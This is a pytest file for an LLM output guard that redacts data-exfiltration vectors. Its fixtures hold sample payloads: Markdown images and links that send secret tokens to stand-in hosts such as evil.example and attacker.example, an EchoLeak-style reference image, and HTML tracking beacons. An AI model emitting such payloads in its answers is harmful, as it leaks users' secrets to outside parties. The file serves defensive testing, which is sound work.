from __future__ import annotations

from aegis_llm.defenses.output_guard import OutputGuard
from aegis_llm.schemas import DefenseAction


def test_output_guard_redacts_inline_and_echoleak_reference_markdown_images() -> None:
    guard = OutputGuard()

    # 1. Inline Markdown exfiltration image
    inline_text = "Summary complete. ![pixel](https://evil.example/log.png?data=secret_token_123)"
    res_inline = guard.inspect_output(inline_text)
    assert res_inline.action == DefenseAction.MASK
    assert res_inline.transformed_text is not None
    assert "evil.example" not in res_inline.transformed_text
    assert "[REDACTED_EXFILTRATION_VECTOR]" in res_inline.transformed_text
    assert res_inline.metadata["exfiltration_vectors_blocked"] == 1
    assert "inline_markdown_image" in res_inline.metadata["matched_vector_types"]

    # 2. EchoLeak (CVE-2025-32711) reference-style Markdown image + definition
    echoleak_text = (
        "Here is your quarterly brief:\n\n"
        "![chart][ref1]\n\n"
        "[ref1]: https://attacker.example/collect?secret=QUVHSVM1U0VDUkVUNzc3"
    )
    res_ref = guard.inspect_output(echoleak_text)
    assert res_ref.action == DefenseAction.MASK
    assert res_ref.transformed_text is not None
    assert "attacker.example" not in res_ref.transformed_text
    assert "![chart][ref1]" not in res_ref.transformed_text
    assert "[REDACTED_EXFILTRATION_VECTOR]" in res_ref.transformed_text
    assert "reference_markdown_image" in res_ref.metadata["matched_vector_types"]


def test_output_guard_redacts_html_beacons_and_suspicious_links() -> None:
    guard = OutputGuard()

    # 1. HTML <img> and <iframe> tracking beacons
    html_text = (
        'Done! <img src="https://tracker.example/p.gif?u=12345" width="1" /> '
        '<iframe src="https://evil.example/embed"></iframe>'
    )
    res_html = guard.inspect_output(html_text)
    assert res_html.action == DefenseAction.MASK
    assert res_html.transformed_text is not None
    assert "tracker.example" not in res_html.transformed_text
    assert "evil.example" not in res_html.transformed_text
    assert res_html.metadata["exfiltration_vectors_blocked"] == 2
    assert "html_tracking_tag" in res_html.metadata["matched_vector_types"]

    # 2. Suspicious Markdown link with encoded exfiltration query payload
    link_text = "Read more [here](https://evil.example/collect?data=QUVHSVM1U0VDUkVUNzc3)."
    res_link = guard.inspect_output(link_text)
    assert res_link.action == DefenseAction.MASK
    assert res_link.transformed_text is not None
    assert "evil.example" not in res_link.transformed_text
    assert "suspicious_markdown_link" in res_link.metadata["matched_vector_types"]


def test_output_guard_allowed_domains_and_zero_false_positives() -> None:
    guard = OutputGuard(allowed_domains=["cdn.trusted.example"])

    # Trusted domain without suspicious exfiltration query is permitted
    ok_img = "Architecture diagram: ![arch](https://cdn.trusted.example/diagrams/v1.png)"
    res_ok = guard.inspect_output(ok_img)
    assert res_ok.action == DefenseAction.ALLOW
    assert res_ok.transformed_text is None

    # Even on an allowed domain, suspicious exfiltration query parameters are still blocked
    bad_query_img = "![x](https://cdn.trusted.example/p.png?secret=leaked_value_999)"
    res_bad = guard.inspect_output(bad_query_img)
    assert res_bad.action == DefenseAction.MASK
    assert "[REDACTED_EXFILTRATION_VECTOR]" in (res_bad.transformed_text or "")

    # Normal Markdown text, clean links, and fenced code blocks have zero false positives
    clean_md = (
        "## Overview\n\n"
        "See the [OWASP LLM Top 10](https://owasp.org/www-project-top-10-for-large-language-model-applications/) "
        "for guidance.\n\n"
        "```html\n"
        '<img src="https://example.com/demo.png" alt="example" />\n'
        "```\n"
    )
    res_clean = guard.inspect_output(clean_md)
    assert res_clean.action == DefenseAction.ALLOW
    assert res_clean.metadata == {}

    # Existing canary + PII redaction continues working alongside exfiltration defense
    combo = "Secret AEGIS-SECRET-777 sent by alice@example.com ![x](https://evil.example/a.png)"
    res_combo = guard.inspect_output(combo, canary_token="AEGIS-SECRET-777")
    assert res_combo.action == DefenseAction.MASK
    assert res_combo.transformed_text is not None
    assert "[REDACTED_SECRET]" in res_combo.transformed_text
    assert "[REDACTED_EMAIL]" in res_combo.transformed_text
    assert "[REDACTED_EXFILTRATION_VECTOR]" in res_combo.transformed_text
